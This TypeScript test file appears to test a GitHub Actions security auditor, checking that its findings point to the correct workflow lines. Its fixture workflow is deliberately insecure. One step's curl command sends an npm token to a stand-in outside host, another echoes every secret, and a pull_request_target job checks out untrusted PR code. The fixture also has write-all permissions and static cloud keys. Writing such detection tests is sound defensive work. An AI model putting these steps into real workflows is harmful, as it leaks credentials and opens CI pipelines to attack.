import { describe, it } from "node:test";
import assert from "node:assert/strict";
import { auditWorkflow } from "./gha-audit.js";
import { at, escapeRegExp, jobLine, lineAt, lineOf } from "./gha-lines.js";
import { parseJobs } from "./gha-skip-gate.js";

// One workflow that trips every gha-audit rule that reads a job, a step or the top level.
const EVERY_RULE = [
  "name: all", //                                            1
  "on:", //                                                  2
  "  pull_request:", //                                      3
  "  pull_request_target:", //                               4
  "permissions:", //                                         5
  "  contents: read", //                                     6
  "  id-token: write", //                                    7
  "  models: read", //                                       8
  "env:", //                                                 9
  "  AWS_ACCESS_KEY_ID: ${{ secrets.AWS_KEY }}", //          10
  "jobs:", //                                                11
  "  changes:", //                                           12
  "    runs-on: ubuntu-latest", //                           13
  "    steps:", //                                           14
  "      - run: echo", //                                    15
  "  test:", //                                              16
  "    needs: changes", //                                   17
  "    if: needs.changes.outputs.src == 'true'", //          18
  "    runs-on: ubuntu-latest", //                           19
  "    permissions: write-all", //                           20
  "    steps:", //                                           21
  "      - uses: actions/checkout@v4", //                    22
  "        with:", //                                        23
  "          ref: ${{ github.event.pull_request.head.sha }}", // 24
  "      - run: npm ci", //                                  25
  "        env:", //                                         26
  "          T: ${{ secrets.NPM_TOKEN }}", //                27
  '      - run: curl -d "${{ secrets.NPM_TOKEN }}" https://collector.example.invalid/x', // 28
  "      - run: echo '${{ toJSON(secrets) }}'", //           29
  "  idle:", //                                              30
  "    runs-on: ubuntu-latest", //                           31
  "    permissions:", //                                     32
  "      id-token: write", //                                33
  "    steps:", //                                           34
  "      - run: echo", //                                    35
  "  gcp:", //                                               36
  "    runs-on: ubuntu-latest", //                           37
  "    steps:", //                                           38
  "      - uses: google-github-actions/auth@v2", //          39
  "        with:", //                                        40
  "          credentials_json: ${{ secrets.GCP }}", //       41
].join("\n");

const WRITE_ALL_TOP =
  "on: push\npermissions: write-all\njobs:\n  a:\n    steps:\n      - run: echo\n";

/** The `file:line` a row carries, in its name or at the start of its detail. */
function located(row: { name: string; detail: string }, file: string): number {
  const re = new RegExp(`${escapeRegExp(file)}:(\\d+)`);
  const m = re.exec(row.name) ?? re.exec(row.detail);
  return m ? Number(m[1]) : 0;
}

describe("gha-audit rows carry file:line (D4)", () => {
  it("every row of a workflow that trips each rule names a line", () => {
    const rows = [
      ...auditWorkflow(EVERY_RULE, "all.yml").map((r) => ({ ...r, file: "all.yml" })),
      ...auditWorkflow(WRITE_ALL_TOP, "top.yml").map((r) => ({ ...r, file: "top.yml" })),
    ];
    const missing = rows.filter((r) => located(r, r.file) === 0).map((r) => r.name);
    assert.deepEqual(missing, []);
    // The fixture must really trip each rule, or the check above proves nothing.
    for (const kind of [
      "unpinned action actions/checkout@v4",
      "pwn-request risk",
      "pull_request_target default block",
      "skippable gate test",
      "workflow-level permissions: write-all",
      "permissions: write-all on job test",
      "workflow-level id-token: write",
      "unused id-token: write on job idle",
      "install scripts run with credentials",
      "workflow-level static AWS key",
      "static GCP key on job gcp",
      "workflow-level models: read",
      "workflow step takes every secret",
      "secret sent to an outside host",
    ]) {
      assert.ok(
        rows.some((r) => r.name.startsWith(kind)),
        `${kind} did not fire on the fixture`,
      );
    }
  });

  it("points at the line that holds what the row names", () => {
    const rows = auditWorkflow(EVERY_RULE, "all.yml");
    const line = (prefix: string) =>
      located(
        rows.find((r) => r.name.startsWith(prefix))!,
        "all.yml",
      );
    assert.equal(line("unpinned action actions/checkout@v4"), 22);
    assert.equal(line("pwn-request risk"), 24);
    assert.equal(line("pull_request_target default block"), 4);
    assert.equal(line("skippable gate test"), 16);
    assert.equal(line("permissions: write-all on job test"), 20);
    assert.equal(line("workflow-level id-token: write"), 7);
    assert.equal(line("unused id-token: write on job idle"), 33);
    assert.equal(line("install scripts run with credentials"), 25);
    assert.equal(line("workflow-level static AWS key"), 10);
    assert.equal(line("static GCP key on job gcp"), 41);
    assert.equal(line("workflow-level models: read"), 8);
    assert.equal(line("workflow step takes every secret"), 29);
    assert.equal(line("secret sent to an outside host"), 28);
    const top = auditWorkflow(WRITE_ALL_TOP, "top.yml");
    assert.equal(
      located(
        top.find((r) => r.name.startsWith("workflow-level permissions"))!,
        "top.yml",
      ),
      2,
    );
  });

  it("keeps the row names, which key kit's findings ledger, free of the line", () => {
    const names = auditWorkflow(EVERY_RULE, "all.yml")
      .map((r) => r.name)
      .filter((n) => !n.startsWith("install scripts"));
    assert.ok(
      names.every((n) => /\(all\.yml\)$/.test(n)),
      names.join("\n"),
    );
  });

  it("counts lines in a CRLF workflow as written", () => {
    const crlf = EVERY_RULE.split("\n").join("\r\n");
    const rows = auditWorkflow(crlf, "all.yml");
    const row = rows.find((r) => r.name.startsWith("unpinned action actions/checkout@v4"))!;
    assert.equal(located(row, "all.yml"), 22);
  });
});

describe("gha-lines helpers", () => {
  const lines = EVERY_RULE.split("\n");

  it("lineOf finds the first matching code line in a range, ignoring comments", () => {
    assert.equal(lineOf(lines, /^permissions\s*:/), 5);
    assert.equal(lineOf(["a: 1 # permissions:", "permissions: {}"], /permissions/), 2);
    assert.equal(lineOf(lines, /^nothing-here$/), 0);
    assert.equal(lineOf(lines, /^runs-on/, 19, 30), 0);
    assert.equal(lineOf(lines, /^runs-on/, 19, 31), 31);
  });

  it("jobLine finds a key inside the job, else the job's header", () => {
    const jobs = parseJobs(EVERY_RULE);
    assert.equal(jobLine(lines, jobs, "idle", /^id-token\s*:/), 33);
    assert.equal(jobLine(lines, jobs, "idle"), 30);
    assert.equal(jobLine(lines, jobs, "idle", /^credentials_json/), 30, "not the next job's line");
    assert.equal(jobLine(lines, jobs, "missing"), 1);
  });

  it("escapeRegExp makes any text a literal, backslashes included", () => {
    assert.ok(new RegExp(`^${escapeRegExp("a\\b.(c)[d]")}$`).test("a\\b.(c)[d]"));
  });

  it("lineAt and at", () => {
    assert.equal(lineAt("a\nb\nc", 4), 3);
    assert.equal(at("ci.yml", 0), "ci.yml:1");
    assert.equal(at("ci.yml", 9), "ci.yml:9");
  });
});
